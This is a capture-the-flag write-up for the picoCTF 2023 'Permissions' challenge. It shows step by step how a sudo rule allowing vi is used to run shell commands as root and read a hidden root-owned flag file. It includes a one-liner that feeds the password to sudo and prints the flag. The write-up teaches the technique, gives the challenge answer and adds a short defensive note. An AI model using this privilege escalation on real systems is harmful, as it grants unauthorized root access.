# Permissions

## Overview

This is a **General Skills** challenge from **picoCTF 2023**, made by *Geoffrey Njogu*.

You get an SSH account on a Linux server. A hidden flag file belongs to `root`, and you are a normal user. The server gives your user one `sudo` permission: the `vi` editor. The hint says `vim`.

## Goal

Use a limited `sudo` rule to read a root-owned file.

## Tools Used

| Tool | What it does |
| --- | --- |
| `ssh` | Logs in to the server. |
| `sudo -l` | Shows what you may run as root. |
| `vi` | A classic text editor with shell features. |

## Important Concepts

- **File ownership and permissions:** the flag is `-rw-r--r-- root root` inside `/root`, and `/root` is `drwx------`, so only root can enter.
- **sudo:** runs a command as root according to `/etc/sudoers`.
- **Editor escape:** `vi` can run shell commands (`:!command`) and open files. Allowing `vi` through sudo is effectively allowing a root shell.
- **Hidden files:** names that start with `.` are not shown by plain `ls`.

## Step-by-Step Explanation

![The Permissions challenge page](images/challenge-overview.png)

### Step 1: Log in

```bash
ssh -p <port> picoplayer@<host>
```

### Step 2: Look around

```bash
id
ls -la
cat /root/flag.txt
```

```text
uid=1001(picoplayer) ...
cat: /root/flag.txt: Permission denied
```

### Step 3: Check sudo

```bash
sudo -l
```

```text
User picoplayer may run the following commands on challenge:
    (ALL) /usr/bin/vi
```

### Step 4: Use vi as root

Open `vi` with sudo, then run a shell command from inside it:

```bash
sudo vi
```

Inside vi, type:

```text
:!ls -la /root
:!cat /root/.flag.txt
```

The `:!` prefix runs a shell command. Because vi runs as root, the command runs as root too.

For a non-interactive version:

```bash
echo '<password>' | sudo -S vi -e -s -c ':!cat /root/.flag.txt' -c ':q!' /dev/null
```

`-e -s` is silent ex mode, `-c` runs one command, and `:q!` quits.

### Step 5: Why the file name matters

The shell listing shows `/root/.flag.txt`, a hidden file. `cat /root/flag.txt` fails because that name does not exist.

## Result

```text
academy{uS1ng_v1m_3dit0r_60fde3d6}
```

## What We Learned

- `sudo -l` is the first check after getting a shell.
- Editors, pagers and interpreters must never be allowed through sudo.
- Hidden files start with a dot.
- Check the exact file name before assuming a permission error.

## Defensive Note

Use `sudoedit` with a fixed file list, or no editor at all. Review `sudoers` rules regularly.
